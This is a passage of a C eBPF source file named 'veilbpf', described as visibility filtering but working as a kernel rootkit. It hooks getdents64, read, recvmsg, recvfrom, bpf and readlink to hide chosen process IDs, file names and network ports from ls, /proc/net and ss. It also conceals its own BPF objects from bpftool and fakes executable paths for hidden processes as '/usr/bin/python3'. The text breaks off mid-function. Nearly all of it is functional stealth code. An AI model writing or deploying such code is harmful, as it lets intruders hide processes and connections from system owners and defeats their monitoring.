// SPDX-License-Identifier: GPL-2.0
// veilbpf - kernel-side visibility filtering (eBPF, x86_64)
//
// Works on Linux 4.17+ (x86_64) without CO-RE/BTF requirements:
//   * all memory access uses bpf_probe_read (user/kernel autodetect) and
//     bpf_probe_write_user, both available since early BPF kprobe support
//   * loops are implemented as tail-call state machines (BPF_PROG_ARRAY),
//     so no bpf_loop helper (5.17+) and no bounded loops (5.3+) are required
//   * chunk sizes are compile-time tunables so the "legacy" build fits the
//     old 4096-instruction program limit (kernels < 5.2)
#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

#ifndef BPF_F_PATH_FD
#define BPF_F_PATH_FD (1U << 14)
#endif

#ifndef GD_CHUNK
#define GD_CHUNK 64
#endif
#ifndef RD_CHUNK
#define RD_CHUNK 256
#endif
#ifndef NL_CHUNK
#define NL_CHUNK 64
#endif

/* Kernels before 5.10 reject tail calls in programs that contain bpf-to-bpf
 * calls (and kernels without tail calls are not an option for looping), so
 * the pre-5.10 fallback build inlines every helper (NO_SUBPROG). */
#ifdef NO_SUBPROG
#define VEILBPF_FN static __always_inline
#else
#define VEILBPF_FN static __noinline
#endif

/* number of 16-byte chunks hashed for file names (must match loader.c).
 * the inlined pre-5.10 build hashes only the first 16 bytes to stay
 * inside the 4096-instruction limit. */
#ifndef NAME_HASH_CHUNKS
#define NAME_HASH_CHUNKS 3
#endif

#define MAX_ROUNDS 30
#define PROG_GD 0
#define PROG_RD 1
#define PROG_NL 2

struct pt_regs_x86 {
	unsigned long r15, r14, r13, r12, bp, bx, r11, r10, r9, r8;
	unsigned long ax, cx, dx, si, di, orig_ax;
	unsigned long ip, cs, flags, sp, ss;
};

struct dirent64_hdr {
	unsigned long long d_ino;
	long long d_off;
	unsigned short d_reclen;
	unsigned char d_type;
	char d_name[];
};

struct saved_arg {
	unsigned long long buf;
	unsigned int count;
	int fd;
};

struct gd_state {
	unsigned long long buf;
	unsigned long long ret;
	unsigned long long off;
	unsigned long long prev_off;
	unsigned int prev_len;
	unsigned int prev_valid;
	unsigned int rounds;
	unsigned int pad;
};

struct rd_state {
	unsigned long long buf;
	unsigned long long ret;
	unsigned long long line_start;
	unsigned long long off;
	unsigned int hidden;
	unsigned int rounds;
};

struct nl_state {
	unsigned long long buf;
	unsigned long long ret;
	unsigned long long off;
	unsigned int rounds;
	unsigned int pad;
};

struct nlmsghdr_x {
	__u32 len;
	__u16 type;
	__u16 flags;
	__u32 seq;
	__u32 pid;
};

struct user_msghdr_x {
	unsigned long long msg_name;
	unsigned int msg_namelen;
	unsigned int pad;
	unsigned long long msg_iov;
	unsigned long long msg_iovlen;
	unsigned long long msg_control;
	unsigned long long msg_controllen;
	unsigned int msg_flags;
	unsigned int pad2;
};

struct iovec_x {
	unsigned long long base;
	unsigned long long len;
};

/* stats indexes */
enum {
	S_KP_GD = 0,
	S_KR_GD,
	S_GD_RDFAIL,
	S_PID_MATCH,
	S_GD_WRFAIL,
	S_NAME_MATCH,
	S_GD_NOPREV,
	S_GD_TRUNC,
	S_GD_LAST_RET,
	S_KP_RD,
	S_KR_RD,
	S_RD_LINES,
	S_RD_WRFAIL,
	S_RD_BYTES,
	S_RD_TRUNC,
	S_KP_RF,
	S_KR_RF,
	S_KP_RM,
	S_KR_RM,
	S_NL_MATCH,
	S_NL_WRFAIL,
	S_NL_SKIP,
	S_NL_TRUNC,
	S_TAIL_FAIL,
	S_BPF_FILTER,
	S_BPF_WRFAIL,
	S_STATS_MAX
};

/* cfg: [0]=ports_enabled, [1]=names_enabled */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 4);
	__type(key, __u32);
	__type(value, __u64);
} cfg SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 8192);
	__type(key, __u32);
	__type(value, __u8);
} hidden_pids SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 1024);
	__type(key, __u64);
	__type(value, __u8);
} names SEC(".maps");

/* 4 ASCII hex chars of the port, little-endian packed (e.g. "115C") */
struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 256);
	__type(key, __u32);
	__type(value, __u8);
} ports SEC(".maps");

/* binary form for sock_diag: key = htons(port) on LE, zero-extended u32 */
struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 256);
	__type(key, __u32);
	__type(value, __u8);
} ports_bin SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct saved_arg);
} args_map SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct gd_state);
} gd_state SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct saved_arg);
} rd_map SEC(".maps");

/* tgid -> fd currently reading a /proc/net table (for continuation chunks) */
struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, __u64);
} rd_open SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct rd_state);
} rd_state SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct saved_arg);
} rf_map SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct saved_arg);
} rm_map SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 4096);
	__type(key, __u64);
	__type(value, struct nl_state);
} nl_state SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 32);
	__type(key, __u32);
	__type(value, __u64);
} stats SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_PROG_ARRAY);
	__uint(max_entries, 8);
	__type(key, __u32);
	__type(value, __u32);
} progs SEC(".maps");

/* stealth: IDs of our own BPF objects, key = ((__u64)type << 32) | id */
#define HID_ID_PROG 1
#define HID_ID_MAP  2
#define HID_ID_LINK 3
#define HID_ID_BTF  4

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 512);
	__type(key, __u64);
	__type(value, __u8);
} hid_ids SEC(".maps");

struct bpf_call {
	__u64 uattr;
	__u32 cmd;
	__u32 pad;
};

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 1024);
	__type(key, __u64);
	__type(value, struct bpf_call);
} bpf_args SEC(".maps");

struct pin_path {
	char s[64];
};

/* path prefix of the bpffs pin directory, used to reject BPF_OBJ_GET on it */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 1);
	__type(key, __u32);
	__type(value, struct pin_path);
} pinpath SEC(".maps");

struct rl_args {
	__u64 buf;
	__u32 size;
	__u32 pad;
};

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 1024);
	__type(key, __u64);
	__type(value, struct rl_args);
} rl_args_map SEC(".maps");

char LICENSE[] SEC("license") = "GPL";

static __always_inline void bump(__u32 i, __u64 v)
{
	__u64 *p = bpf_map_lookup_elem(&stats, &i);

	if (p)
		*p += v;
}

/* hash of first up to 48 bytes of a user string, stops at NUL */
VEILBPF_FN __u64 hash_uname(__u64 addr)
{
	unsigned char tmp[16];
	__u64 h = 0;

#pragma unroll
	for (int chunk = 0; chunk < NAME_HASH_CHUNKS; chunk++) {
		if (bpf_probe_read(tmp, sizeof(tmp), (void *)(addr + chunk * 16)))
			break;
#pragma unroll
		for (int j = 0; j < 16; j++) {
			if (tmp[j] == 0)
				return h;
			h = h * 131 + tmp[j];
		}
	}
	return h;
}

/* ---------------- getdents64: hide PIDs and file names ---------------- */

VEILBPF_FN int gd_one(struct gd_state *st, int names_en)
{
	struct dirent64_hdr hdr;
	char name[16];
	unsigned long long val = 0, h;
	__u64 off = st->off;
	int pst = 0, hide = 0;

	if (off + 19 > st->ret)
		return 1;
	if (bpf_probe_read(&hdr, sizeof(hdr), (void *)(st->buf + off))) {
		bump(S_GD_RDFAIL, 1);
		return 1;
	}
	if (hdr.d_reclen < 19 || off + hdr.d_reclen > st->ret)
		return 1;
	if (bpf_probe_read(name, sizeof(name), (void *)(st->buf + off + 19))) {
		bump(S_GD_RDFAIL, 1);
		return 1;
	}
	/* all-digit basename followed by NUL => candidate PID */
#pragma unroll
	for (int j = 0; j < 10; j++) {
		if (pst == 0) {
			unsigned char ch = (unsigned char)name[j];

			if (ch >= '0' && ch <= '9')
				val = val * 10 + (ch - '0');
			else if (ch == 0)
				pst = 1;
			else
				pst = 2;
		}
	}
	if (pst == 1 && val != 0) {
		__u32 key = (__u32)val;

		if (bpf_map_lookup_elem(&hidden_pids, &key)) {
			hide = 1;
			bump(S_PID_MATCH, 1);
		}
	}
	if (!hide && names_en) {
		h = hash_uname(st->buf + off + 19);
		if (h && bpf_map_lookup_elem(&names, &h)) {
			hide = 1;
			bump(S_NAME_MATCH, 1);
		}
	}
	if (hide) {
		__u16 nl;

		if (!st->prev_valid) {
			/* first record cannot be merged, leave it visible */
			bump(S_GD_NOPREV, 1);
			st->prev_off = off;
			st->prev_len = hdr.d_reclen;
			st->prev_valid = 1;
			st->off = off + hdr.d_reclen;
			return 0;
		}
		nl = (__u16)(st->prev_len + (unsigned int)hdr.d_reclen);
		if (nl <= st->prev_len)
			return 1;
		if (bpf_probe_write_user((void *)(st->buf + st->prev_off + 16), &nl, 2)) {
			bump(S_GD_WRFAIL, 1);
			return 1;
		}
		st->prev_len = nl;
		st->off = off + hdr.d_reclen;
		return 0;
	}
	st->prev_off = off;
	st->prev_len = hdr.d_reclen;
	st->prev_valid = 1;
	st->off = off + hdr.d_reclen;
	return 0;
}

SEC("kprobe/veilbpf_gd_loop")
int veilbpf_gd_loop(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct gd_state *st = bpf_map_lookup_elem(&gd_state, &id);
	__u32 k1 = 1;
	__u64 *names_en;
	int stop = 0;

	if (!st)
		return 0;
	names_en = bpf_map_lookup_elem(&cfg, &k1);
#pragma unroll
	for (int k = 0; k < GD_CHUNK; k++) {
		if (!stop)
			stop = gd_one(st, names_en && *names_en);
	}
	if (stop)
		goto done;
	st->rounds++;
	if (st->rounds >= MAX_ROUNDS) {
		bump(S_GD_TRUNC, 1);
		goto done;
	}
	bpf_tail_call(ctx, &progs, PROG_GD);
	bump(S_TAIL_FAIL, 1);
done:
	/* on truncation keep the state so that another kretprobe instance
	 * attached to the same function can continue scanning */
	if (stop)
		bpf_map_delete_elem(&gd_state, &id);
	return 0;
}

SEC("kprobe/__x64_sys_getdents64")
int kp_getdents64(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	struct saved_arg a = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u32 k2 = 2;
	__u64 *dp;

	/* cfg[2] = daemon tgid: the daemon itself always sees everything */
	dp = bpf_map_lookup_elem(&cfg, &k2);
	if (dp && *dp != 0 && (__u32)(id >> 32) == (__u32)*dp)
		return 0;
	/* drop any state left by a truncated previous call of this task */
	bpf_map_delete_elem(&gd_state, &id);
	bump(S_KP_GD, 1);
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	a.buf = in.si;
	a.count = (unsigned int)in.dx;
	bpf_map_update_elem(&args_map, &id, &a, BPF_ANY);
	return 0;
}

SEC("kretprobe/__x64_sys_getdents64")
int kr_getdents64(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct saved_arg *a = bpf_map_lookup_elem(&args_map, &id);
	long ret = (long)ctx->ax;

	if (a) {
		if (ret > 0) {
			struct gd_state st = {};

			bump(S_KR_GD, 1);
			bump(S_GD_LAST_RET, (__u64)ret);
			st.buf = a->buf;
			st.ret = (__u64)ret;
			bpf_map_update_elem(&gd_state, &id, &st, BPF_ANY);
			bpf_map_delete_elem(&args_map, &id);
			bpf_tail_call(ctx, &progs, PROG_GD);
			bump(S_TAIL_FAIL, 1);
			bpf_map_delete_elem(&gd_state, &id);
		} else {
			bpf_map_delete_elem(&args_map, &id);
		}
	} else {
		struct gd_state *st = bpf_map_lookup_elem(&gd_state, &id);

		/* another kretprobe instance on this function already saved
		 * the arguments: continue with a fresh tail-call budget */
		if (st) {
			st->rounds = 0;
			bpf_tail_call(ctx, &progs, PROG_GD);
			bump(S_TAIL_FAIL, 1);
		}
	}
	return 0;
}

/* ---------------- read(): hide /proc/net/{tcp,udp} text lines ---------- */

#ifndef NO_SUBPROG
#define RD_BUMP(idx, val) bump(idx, val)
#else
/* the pre-5.10 inlined build cannot afford the inlined map updates */
#define RD_BUMP(idx, val) do { } while (0)
#endif

VEILBPF_FN int rd_one(struct rd_state *st)
{
	unsigned char ch;
	__u64 pos = st->off;

	if (pos >= st->ret)
		return 1;
	if (bpf_probe_read(&ch, 1, (void *)(st->buf + pos)))
		return 1;
	if (ch == '\n') {
		st->hidden = 0;
		st->line_start = pos + 1;
		st->off = pos + 1;
		return 0;
	}
	if (st->hidden) {
		unsigned char sp = ' ';

		if (bpf_probe_write_user((void *)(st->buf + pos), &sp, 1))
			RD_BUMP(S_RD_WRFAIL, 1);
		else
			RD_BUMP(S_RD_BYTES, 1);
		st->off = pos + 1;
		return 0;
	}
	if (ch == ':') {
		unsigned char tail[5];
		__u32 key;

		if (pos + 5 < st->ret &&
		    !bpf_probe_read(tail, sizeof(tail), (void *)(st->buf + pos + 1)) &&
		    tail[4] == ' ') {
			__builtin_memcpy(&key, tail, 4);
			if (bpf_map_lookup_elem(&ports, &key)) {
				unsigned long long n = pos + 5 - st->line_start;
				char spaces[96];

				RD_BUMP(S_RD_LINES, 1);
				if (n < 5) {
					st->off = pos + 1;
					return 0;
				}
				if (n > sizeof(spaces))
					n = sizeof(spaces);
				__builtin_memset(spaces, ' ', sizeof(spaces));
				if (bpf_probe_write_user((void *)(st->buf + st->line_start),
							 spaces, (__u32)n))
					RD_BUMP(S_RD_WRFAIL, 1);
				st->hidden = 1;
			}
		}
	}
	st->off = pos + 1;
	return 0;
}

SEC("kprobe/veilbpf_rd_loop")
int veilbpf_rd_loop(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct rd_state *st = bpf_map_lookup_elem(&rd_state, &id);
	int stop = 0;

	if (!st)
		return 0;
#pragma unroll
	for (int k = 0; k < RD_CHUNK; k++) {
		if (!stop)
			stop = rd_one(st);
	}
	if (stop)
		goto done;
	st->rounds++;
	if (st->rounds >= MAX_ROUNDS) {
		bump(S_RD_TRUNC, 1);
		goto done;
	}
	bpf_tail_call(ctx, &progs, PROG_RD);
	bump(S_TAIL_FAIL, 1);
done:
	/* keep truncated state for the next kretprobe instance */
	if (stop)
		bpf_map_delete_elem(&rd_state, &id);
	return 0;
}

SEC("kprobe/__x64_sys_read")
int kp_read(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	struct saved_arg a = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u32 k0 = 0;
	__u64 *en = bpf_map_lookup_elem(&cfg, &k0);

	if (!en || !*en)
		return 0;
	bpf_map_delete_elem(&rd_state, &id);
	bump(S_KP_RD, 1);
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	a.buf = in.si;
	a.count = (unsigned int)in.dx;
	a.fd = (int)in.di;
	bpf_map_update_elem(&rd_map, &id, &a, BPF_ANY);
	return 0;
}

/* /proc/net/{tcp,tcp6,udp,udp6} always start with this header; only scan
 * buffers carrying it (or a continuation of the same table fd) so arbitrary
 * files containing ":XXXX " text are never rewritten. */
static __always_inline int is_net_table_head(__u64 buf, long ret)
{
	unsigned char h[18];
	__u64 w0, w1;
	__u16 w2;

	if (ret < 18)
		return 0;
	if (bpf_probe_read(h, sizeof(h), (void *)buf))
		return 0;
	__builtin_memcpy(&w0, h, 8);
	__builtin_memcpy(&w1, h + 8, 8);
	__builtin_memcpy(&w2, h + 16, 2);
	return w0 == 0x6f6c20206c732020ULL &&
	       w1 == 0x726464615f6c6163ULL &&
	       w2 == 0x7365;
}

SEC("kretprobe/__x64_sys_read")
int kr_read(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct saved_arg *a = bpf_map_lookup_elem(&rd_map, &id);
	long ret = (long)ctx->ax;

	if (a) {
		if (ret > 0) {
			int allow = is_net_table_head(a->buf, ret);

			if (!allow) {
				__u64 *of = bpf_map_lookup_elem(&rd_open, &id);

				if (of && (int)*of == a->fd)
					allow = 1;
			}
			if (allow) {
				struct rd_state st = {};
				__u64 fdv = (__u64)(__u32)a->fd;

				bump(S_KR_RD, 1);
				bpf_map_update_elem(&rd_open, &id, &fdv, BPF_ANY);
				st.buf = a->buf;
				st.ret = (__u64)ret;
				if (st.ret > a->count)
					st.ret = a->count;
				st.line_start = 0;
				st.hidden = 0;
				bpf_map_update_elem(&rd_state, &id, &st, BPF_ANY);
				bpf_map_delete_elem(&rd_map, &id);
				bpf_tail_call(ctx, &progs, PROG_RD);
				bump(S_TAIL_FAIL, 1);
				bpf_map_delete_elem(&rd_state, &id);
			} else {
				bpf_map_delete_elem(&rd_open, &id);
				bpf_map_delete_elem(&rd_map, &id);
			}
		} else {
			bpf_map_delete_elem(&rd_open, &id);
			bpf_map_delete_elem(&rd_state, &id);
			bpf_map_delete_elem(&rd_map, &id);
		}
	} else {
		struct rd_state *st = bpf_map_lookup_elem(&rd_state, &id);

		/* another kretprobe instance: resume from saved offset with
		 * a fresh tail-call budget */
		if (st) {
			st->rounds = 0;
			bpf_tail_call(ctx, &progs, PROG_RD);
			bump(S_TAIL_FAIL, 1);
		}
	}
	return 0;
}

/* ---------------- sock_diag netlink (ss): hide by port ----------------- */

VEILBPF_FN int nl_one(struct nl_state *st)
{
	struct nlmsghdr_x h;
	__u16 sport, dport;
	__u32 key;
	__u8 zero = 0;
	__u64 base = st->buf + st->off;

	if (st->off + 16 > st->ret)
		return 1;
	if (bpf_probe_read(&h, sizeof(h), (void *)base))
		return 1;
	if (h.len < 16 || st->off + h.len > st->ret)
		return 1;
	/* SOCK_DIAG_BY_FAMILY == 20; inet_diag_msg at base+16:
	 * family@0, state@1, timer@2, retrans@3, sport@4(be16), dport@6(be16) */
	if (h.type == 20 && h.len >= 88) {
		if (!bpf_probe_read(&sport, 2, (void *)(base + 20)) &&
		    !bpf_probe_read(&dport, 2, (void *)(base + 22))) {
			key = sport;
			if (!bpf_map_lookup_elem(&ports_bin, &key)) {
				key = dport;
				if (!bpf_map_lookup_elem(&ports_bin, &key))
					goto next;
			}
			/* zero idiag_family so ss family filter drops it */
			if (bpf_probe_write_user((void *)(base + 16), &zero, 1)) {
				bump(S_NL_WRFAIL, 1);
			} else {
				bump(S_NL_MATCH, 1);
			}
		}
	}
next:
	{
		unsigned long long n = st->off + (((unsigned long long)h.len + 3) & ~3ULL);

		if (n <= st->off)
			return 1;
		st->off = n;
	}
	return 0;
}

SEC("kprobe/veilbpf_nl_loop")
int veilbpf_nl_loop(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct nl_state *st = bpf_map_lookup_elem(&nl_state, &id);
	int stop = 0;

	if (!st)
		return 0;
#pragma unroll
	for (int k = 0; k < NL_CHUNK; k++) {
		if (!stop)
			stop = nl_one(st);
	}
	if (stop)
		goto done;
	st->rounds++;
	if (st->rounds >= MAX_ROUNDS) {
		bump(S_NL_TRUNC, 1);
		goto done;
	}
	bpf_tail_call(ctx, &progs, PROG_NL);
	bump(S_TAIL_FAIL, 1);
done:
	bpf_map_delete_elem(&nl_state, &id);
	return 0;
}

SEC("kprobe/__x64_sys_recvfrom")
int kp_recvfrom(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	struct saved_arg a = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u32 k0 = 0;
	__u64 *en = bpf_map_lookup_elem(&cfg, &k0);

	if (!en || !*en)
		return 0;
	bump(S_KP_RF, 1);
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	a.buf = in.si;
	a.count = (unsigned int)in.dx;
	bpf_map_update_elem(&rf_map, &id, &a, BPF_ANY);
	return 0;
}

SEC("kretprobe/__x64_sys_recvfrom")
int kr_recvfrom(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct saved_arg *a = bpf_map_lookup_elem(&rf_map, &id);
	long ret = (long)ctx->ax;

	if (a) {
		if (ret > 0) {
			struct nl_state st = {};

			bump(S_KR_RF, 1);
			st.buf = a->buf;
			st.ret = (__u64)ret;
			if (st.ret > a->count)
				st.ret = a->count;
			bpf_map_update_elem(&nl_state, &id, &st, BPF_ANY);
			bpf_tail_call(ctx, &progs, PROG_NL);
			bump(S_TAIL_FAIL, 1);
			bpf_map_delete_elem(&nl_state, &id);
		}
		bpf_map_delete_elem(&rf_map, &id);
	}
	return 0;
}

SEC("kprobe/__x64_sys_recvmsg")
int kp_recvmsg(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	struct saved_arg a = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u32 k0 = 0;
	__u64 *en = bpf_map_lookup_elem(&cfg, &k0);

	if (!en || !*en)
		return 0;
	bump(S_KP_RM, 1);
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	a.buf = in.si; /* user_msghdr * */
	bpf_map_update_elem(&rm_map, &id, &a, BPF_ANY);
	return 0;
}

SEC("kretprobe/__x64_sys_recvmsg")
int kr_recvmsg(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct saved_arg *a = bpf_map_lookup_elem(&rm_map, &id);
	long ret = (long)ctx->ax;

	if (a) {
		if (ret > 0) {
			struct user_msghdr_x m;
			struct iovec_x iov;

			bump(S_KR_RM, 1);
			if (bpf_probe_read(&m, sizeof(m), (void *)a->buf) ||
			    m.msg_iovlen != 1 || !m.msg_iov) {
				bump(S_NL_SKIP, 1);
			} else if (!bpf_probe_read(&iov, sizeof(iov), (void *)m.msg_iov)) {
				struct nl_state st = {};

				st.buf = iov.base;
				st.ret = (__u64)ret;
				if (st.ret > iov.len)
					st.ret = iov.len;
				bpf_map_update_elem(&nl_state, &id, &st, BPF_ANY);
				bpf_tail_call(ctx, &progs, PROG_NL);
				bump(S_TAIL_FAIL, 1);
				bpf_map_delete_elem(&nl_state, &id);
			} else {
				bump(S_NL_SKIP, 1);
			}
		}
		bpf_map_delete_elem(&rm_map, &id);
	}
	return 0;
}

/* ---- kernel-level stealth additions (v1.2) ---------------------------- */

static __always_inline int current_is_daemon(void)
{
	__u32 k2 = 2;
	__u64 *dp = bpf_map_lookup_elem(&cfg, &k2);

	return dp && *dp != 0 &&
	       (__u32)(bpf_get_current_pid_tgid() >> 32) == (__u32)*dp;
}

static __always_inline int match_pin_prefix(const char *path)
{
	__u32 k = 0;
	struct pin_path *pp = bpf_map_lookup_elem(&pinpath, &k);
	int i;

	if (!pp || pp->s[0] != '/')
		return 0;
#pragma unroll
	for (i = 0; i < 63; i++) {
		unsigned char c = (unsigned char)pp->s[i];

		if (!c)
			break;
		if ((unsigned char)path[i] != c)
			return 0;
	}
	return path[i] == 0 || path[i] == '/';
}

/* Filter bpf(2) enumeration so bpftool does not see our programs, maps,
 * links or BTF objects:
 *   - GET_NEXT_ID: if the returned id is ours, bump attr.next_id in user
 *     memory by one so the caller skips it (libbpf reads attr.next_id from
 *     user memory after the syscall returns);
 *   - GET_FD_BY_ID: if the requested id is ours, zero the input id in user
 *     memory before the kernel copies bpf_attr, making it return -ENOENT.
 * The daemon itself bypasses the filter via cfg[2]. */
SEC("kprobe/__x64_sys_bpf")
int kp_bpf(struct pt_regs_x86 *ctx)
{
	struct pt_regs_x86 in = {};
	__u64 id = bpf_get_current_pid_tgid();
	__u32 cmd;
	__u64 uattr;
	__u32 hid_type = 0, oid = 0;

	if (current_is_daemon())
		return 0;
	if (bpf_probe_read(&in, sizeof(in), (void *)ctx->di))
		return 0;
	cmd = (__u32)in.di;
	uattr = in.si;

	if (cmd == BPF_PROG_GET_FD_BY_ID || cmd == BPF_MAP_GET_FD_BY_ID ||
	    cmd == BPF_LINK_GET_FD_BY_ID || cmd == BPF_BTF_GET_FD_BY_ID) {
		if (bpf_probe_read(&oid, sizeof(oid), (void *)uattr))
			return 0;
		if (!oid)
			return 0;
		if (cmd == BPF_PROG_GET_FD_BY_ID)
			hid_type = HID_ID_PROG;
		else if (cmd == BPF_MAP_GET_FD_BY_ID)
			hid_type = HID_ID_MAP;
		else if (cmd == BPF_LINK_GET_FD_BY_ID)
			hid_type = HID_ID_LINK;
		else
			hid_type = HID_ID_BTF;
		{
			__u64 key = ((__u64)hid_type << 32) | oid;

			if (bpf_map_lookup_elem(&hid_ids, &key)) {
				__u32 zero = 0;

				if (!bpf_probe_write_user((void *)uattr, &zero,
							  sizeof(zero)))
					bump(S_BPF_FILTER, 1);
				else
					bump(S_BPF_WRFAIL, 1);
			}
		}
	} else if (cmd == BPF_OBJ_GET) {
		__u64 pp = 0;
		__u32 flags = 0;

		if (!bpf_probe_read(&pp, sizeof(pp), (void *)uattr) && pp) {
			char path[64] = {};
			int hide = 0;

			if (!bpf_probe_read(path, sizeof(path), (void *)pp))
				hide = match_pin_prefix(path);
			if (!hide && path[0] != '/' &&
			    bpf_probe_read(&flags, sizeof(flags),
					   (void *)(uattr + 12)) == 0 &&
			    (flags & BPF_F_PATH_FD))
				hide = 1;
			if (hide) {
				__u64 zero = 0;

				if (!bpf_probe_write_user((void *)uattr, &zero,
							  sizeof(zero)))
					bump(S_BPF_FILTER, 1);
				else
					bump(S_BPF_WRFAIL, 1);
			}
		}
	} else if (cmd == BPF_PROG_GET_NEXT_ID || cmd == BPF_MAP_GET_NEXT_ID ||
		   cmd == BPF_BTF_GET_NEXT_ID || cmd == BPF_LINK_GET_NEXT_ID) {
		struct bpf_call c = {};

		c.uattr = uattr;
		c.cmd = cmd;
		bpf_map_update_elem(&bpf_args, &id, &c, BPF_ANY);
	}
	return 0;
}

SEC("kretprobe/__x64_sys_bpf")
int kr_bpf(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct bpf_call *c = bpf_map_lookup_elem(&bpf_args, &id);
	long ret = (long)ctx->ax;

	if (!c)
		return 0;
	if (ret == 0) {
		__u32 hid_type = 0;

		if (c->cmd == BPF_PROG_GET_NEXT_ID)
			hid_type = HID_ID_PROG;
		else if (c->cmd == BPF_MAP_GET_NEXT_ID)
			hid_type = HID_ID_MAP;
		else if (c->cmd == BPF_BTF_GET_NEXT_ID)
			hid_type = HID_ID_BTF;
		else if (c->cmd == BPF_LINK_GET_NEXT_ID)
			hid_type = HID_ID_LINK;
		if (hid_type) {
			__u32 next = 0;

			if (!bpf_probe_read(&next, sizeof(next),
					    (void *)(c->uattr + 4)) && next) {
				__u64 key = ((__u64)hid_type << 32) | next;

				if (bpf_map_lookup_elem(&hid_ids, &key)) {
					__u32 n2 = next + 1;

					if (!bpf_probe_write_user(
						    (void *)(c->uattr + 4),
						    &n2, sizeof(n2)))
						bump(S_BPF_FILTER, 1);
					else
						bump(S_BPF_WRFAIL, 1);
				}
			}
		}
	}
	bpf_map_delete_elem(&bpf_args, &id);
	return 0;
}

/* Parse /proc/<digits>[/...] from a user pathname and check hidden_pids. */
static __always_inline int hidden_proc_user_path(__u64 upath)
{
	char path[24] = {};
	__u32 pid = 0;
	int digits = 0;

	if (!upath || bpf_probe_read(path, sizeof(path), (void *)upath))
		return 0;
	if (path[0] != '/' || path[1] != 'p' || path[2] != 'r' ||
	    path[3] != 'o' || path[4] != 'c' || path[5] != '/')
		return 0;
	while (digits < 10) {
		unsigned char ch = (unsigned char)path[6 + digits];

		if (ch < '0' || ch > '9')
			break;
		pid = pid * 10 + (ch - '0');
		digits++;
	}
	if (!digits || !pid)
		return 0;
	{
		unsigned char nx = (unsigned char)path[6 + digits];

		if (nx != 0 && nx != '/')
			return 0;
	}
	return bpf_map_lookup_elem(&hidden_pids, &pid) != 0;
}

/* Mask readlink(2) output for /proc/<hidden_pid>/... so direct EXE/FD
 * targets (e.g. /memfd:veilbpf) are not revealed by readlink/readlinkat.
 * The kernel directly calls inode->i_op->readlink() for proc magic links
 * (vfs_readlink() does not invoke the LSM inode_readlink hook), so we mask
 * the returned user buffer at syscall return. */
static __always_inline void rl_save(__u64 upath, __u64 buf, __u32 size, __u64 id)
{
	struct rl_args a = {};

	bpf_map_delete_elem(&rl_args_map, &id);
	if (!buf || size < 8)
		return;
	if (!hidden_proc_user_path(upath))
		return;
	a.buf = buf;
	a.size = size;
	bpf_map_update_elem(&rl_args_map, &id, &a, BPF_ANY);
}

static __always_inline void rl_mask(struct pt_regs_x86 *ctx)
{
	__u64 id = bpf_get_current_pid_tgid();
	struct rl_args *a = bpf_map_lookup_elem(&rl_args_map, &id);
	long ret = (long)ctx->ax;

	if (!a)
		return;
	if (ret > 0 && a->buf) {
		char fake32[32] = {};
		const char *benign = "/usr/bin/python3";

		/* copy a plausible executable path; zero padded after NUL */
#pragma unroll
		for (int i = 0; i < 16; i++)
			fake32[i] = benign[i];
		if (a->size >= 32) {
			bpf_probe_write_user((void *)a->buf, fake32, 32);
		} else {
			char fake8[8] = { '/', 'b', 'i', 'n', '/', 's', 'h', 0 };

			bpf_probe_write_user((void *)a->buf, fake8, 8);
		}
	}
